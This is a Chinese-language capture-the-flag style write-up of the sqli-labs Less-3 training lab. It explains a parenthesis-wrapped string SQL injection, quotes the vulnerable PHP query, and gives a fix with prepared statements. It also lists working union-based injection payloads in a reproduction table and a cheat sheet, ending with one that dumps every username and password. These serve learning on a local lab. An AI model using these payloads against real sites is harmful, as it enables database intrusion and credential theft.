# sqli-labs Less-3 Writeup

- 日期：2026-12-19
- 环境：Kali Linux 2026.3 · Apache · PHP 8.4 · MariaDB 11.8 · sqli-labs
- 类型：字符型注入（带括号）/ 联合查询注入
- 状态：已完成

## 1. 一句话结论

这关的区别在于除了单引号之外还要加括号，漏洞是$sql="SELECT * FROM users WHERE id=('$id') LIMIT 0,1";

## 2. 源码定位

页面接收：`GET /sqli-labs/Less-3/?id=____`

关键代码：

```php
22  $id=$_GET['id'];
31  $sql="SELECT * FROM users WHERE id=('$id') LIMIT 0,1";
32  $result=mysqli_query($GLOBALS["___mysqli_ston"], $sql);
33  $row = mysqli_fetch_array($result);
...
38  echo 'Your Login name:'. $row['username'];
40  echo 'Your Password:' .$row['password'];
```

我的理解：

- `$_GET['id']`：获取 URL 里面的 ID
- `WHERE id=('$id')`：___多了半边括号，所以不仅要补单引号还要补半边括号才是正确语法
- `mysqli_query(...)` / `mysqli_fetch_array(...)`：执行语句，只取第一行
- 页面 echo 的两个字段：回显第 2、3 列

报错分支：

```php
46  print_r(mysqli_error($GLOBALS["___mysqli_ston"]));
```

它在当前环境里为什么**看不到报错内容**：第 18 行 `error_reporting(0)` 把输出关掉了；同时 PHP 8.4 里 mysqli 默认在查询出错时抛 `mysqli_sql_exception` 异常，这是未捕获的致命错误，被 `error_reporting(0)` 压住不显示，页面就空白，第 46 行 `print_r` 分支根本走不到。想看报错：去掉 `error_reporting(0)`（会看到 Fatal error 异常信息），或在查询前加 `mysqli_report(MYSQLI_REPORT_OFF);` 让查询出错只返回 false，才会走到第 46 行。

## 3. 复现步骤

> 「参数」列只写 `id=` 后面的内容，方便别人复现。

| # | 目的 | 参数 | 页面回显 | 说明了什么 |
|---|---|---|---|---|
| 1 | 正常访问 | `1` | 正常输出 | 页面能够被正常访问 |
| 2 | 加单引号对照 | `1'` | 空白 | 语法错误 |
| 3 | 补一个右括号 | `1')` | 空白 | 语法错误|
| 4 | 再注释掉尾巴 | `1') --+` | 正常输出 | 此时才为正确语法 |
| 5 | Less-1 的 payload 套用 | `1' --+` | 空白 | 括号不配对 |
| 6 | 判断列数 | `1') order by 3 --+` / `1') order by 4 --+` | 3 正常输出，4 只有 welcome | 只有三列，所以 3 正常输出，4 语句错误 |
| 7 | 找回显位 | `-1') union select 1,2,3 --+` | username=2，password=3 | -1 本身查不到结果，union 拼上去一行 1,2,3，输出的就是这一行的第 2、3 列 |
| 8 | 查库名 | `-1') union select 1,database(),3 --+` | security，3 | 逻辑同 123，只是把第 2 列换成函数，select 时函数执行，回显库名 |
| 9 | 查表名 | `-1') union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database() --+` | emails,uagents,referers,users | security 库里的四张表名 |
| 10 | 查列名 | `-1') union select 1,group_concat(column_name),3 from information_schema.columns where table_schema=database() and table_name='users' --+` | id,username,password | 限定当前库后只返回 users 的三列；不加 `table_schema=database()` 会把另外两张同名表一起查出来 |
| 11 | 取数据 | `-1') union select 1,group_concat(username,0x3a,password),3 from users --+` | 13 组账号密码 | 0x3a 是冒号的十六进制写法，输出结果为 账号:密码 |

## 4. 原理解释（不看笔记，用自己的话答）

1. 为什么这关要用 `')` 而不是像 Less-1 那样只用 `'`？`1'` 和 `1')` 分别卡在哪？
   答：模板是 `id=('$id')`，单引号外面还套了一层括号。`1'` 只闭合了字符串，留下页面里的左括号 `(` 没有右括号配；`1')` 闭合了字符串和左括号，但页面后面的尾巴 `') LIMIT 0,1` 还挂在后面，引号仍然不配对；两种情况都是语法错误，整页空白。
2. 为什么 `1') --+` 能恢复正常？此时 `--+` 把哪一段变成了注释，不写它会出什么问题？
   答：`--+` 里的 `+` 解码成空格，`-- ` 把页面在 `$id` 之后自带的 `') LIMIT 0,1` 整段注释掉。拼出来是 `SELECT * FROM users WHERE id=('1') -- ') LIMIT 0,1`，引号和括号都正好配平。不写的话剩下尾巴里的 `'` 会开启一个没闭合的字符串，语法错误，页面只剩 Welcome。
3. 把 Less-1 的 `1' --+` 拿来用会怎样？拼完的 SQL 是哪句，哪里不平衡？
   答：拼成 `SELECT * FROM users WHERE id=('1' -- ') LIMIT 0,1`。字符串被 `'` 闭合了，但页面 `id=(` 的那个左括号没有右括号来配（输入里没 `)`，尾巴又被注释掉了），括号不平衡，语法错误，整页空白。
4. 如果看不到源码，只能从 URL 试，你怎么判断这关的闭合是 `'` 还是 `')`？
   答：固定用 `id=1` 加闭合再补 `--+`，四种组合各试一次：`1 --+`、`1' --+`、`1') --+`、`1) --+`。哪条正常回显 Dumb/Dumb，对应的就是正确闭合。本关 `1' --+` 空白、`1') --+` 正常，所以闭合是 `')`。
5. 这关的 `--+` 还能省略吗？（对比 Less-2）试试 `?id=1') order by 3`，结果说明什么？
   答：不能省。Less-2 模板 `id=$id` 后面只剩 ` LIMIT 0,1`，本身是合法 SQL，所以能省；Less-3 模板 `id=('$id')` 在 `$id` 后面还挂着 `') LIMIT 0,1`，不注释掉就会多出没配对的引号和括号造成语法错误，所以必须带 `--+`。实测 `?id=1') order by 3` 页面空白，也印证了这一点。
6. 页面标题写着“Error Based”，为什么这里看不到报错？和 Less-2 的原因一样吗？
   答：一样。`error_reporting(0)` 关掉了报错显示，且 PHP 8.4 下 mysqli 查询出错会直接抛 `mysqli_sql_exception` 异常中止，第 46 行的 `print_r(mysqli_error())` 分支走不到，所以出错只看到空白。

## 5. 漏洞根因与修复

- 根因（一句话）：`$sql="SELECT * FROM users WHERE id=('$id') LIMIT 0,1";` 把 URL 输入原样拼进字符串位置，`('$id')` 只要补上 `')` 闭合、再用 `--+` 剪掉尾巴，后面的 `order by`、`union select` 就会被当成 SQL 语法执行。
- 修复：预处理语句思路和 Less-1、Less-2 一致，括号不影响占位符写法。`WHERE id = ?` 需要改成 `WHERE id = (?)` 吗？
  我的回答：不需要。括号只是把原模板里的字符串包了一层，`?` 本身占的就是“一个值”的位置，直接 `WHERE id = ?` 即可；写成 `WHERE id = (?)` 也能跑，但没必要。

```php
$id = $_GET['id'];

$pdo = new PDO('mysql:host=localhost;dbname=security;charset=utf8mb4', 'sqli', 'sqli');

$stmt = $pdo->prepare('SELECT * FROM users WHERE id = ? LIMIT 1');
$stmt->execute([$id]);
$row = $stmt->fetch(PDO::FETCH_ASSOC);

if ($row) {
    echo 'Your Login name: ' . $row['username'];
    echo '<br>';
    echo 'Your Password: ' . $row['password'];
} else {
    echo '用户不存在';
}
```

- 其他加固：与 Less-1 相同（密码加盐哈希存储、数据库账号只授业务库最小权限、关闭报错回显）。

## 6. 收获与遗留问题

- 收获：`SELECT ... WHERE` 这部分是我不看见的，我在尝试通过不同的攻击来判断它的 SQL 是怎么写的。确认闭合方式可以用“`1` + 候选闭合符号 + `--+`”四种组合各试一次，哪一种正常回显 Dumb/Dumb 就是它；闭合对了之后，查列数、union 回显、查库表列取数据的流程和 Less-1、Less-2 完全通用。
- 回看：闭合探测的四种组合已经掌握；“`--+` 什么时候必须带”还要再巩固一下（看尾巴是否还有没配对的引号或括号）；报错注入和后面的盲注关卡还没做过。

## 附：payload 速查

> 仅用于本地靶场 `http://localhost/sqli-labs/Less-3/`，只贴 `id=` 后面的内容。

| 用途 | payload |
|---|---|
| 正常访问 | `1` |
| 闭合对照 | `1'` / `1')` / `1') --+` |
| Less-1 payload 套用 | `1' --+` |
| 判断列数 | `1') order by 3 --+`（正常）/ `1') order by 4 --+`（空白） |
| 找会回显的列 | `-1') union select 1,2,3 --+` |
| 查当前库 | `-1') union select 1,database(),3 --+` |
| 查库里的表 | `-1') union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database() --+` |
| 查 `users` 的列 | `-1') union select 1,group_concat(column_name),3 from information_schema.columns where table_schema=database() and table_name='users' --+` |
| 一次拖出全部账号密码 | `-1') union select 1,group_concat(username,0x3a,password),3 from users --+` |

要点备忘：
- 闭合方式：`')`（模板为 `id=('$id')`，补 `'` 和 `)` 再 `--+`）`
- 结果 3 列，回显位第 2、3 列，当前库 `security`；
- `-1` 让前半句查空，union 行才排到第一行被 `LIMIT 0,1` 取到；
- 跳出闭合后，`union select` 之后的部分与 Less-1、Less-2 完全一样。
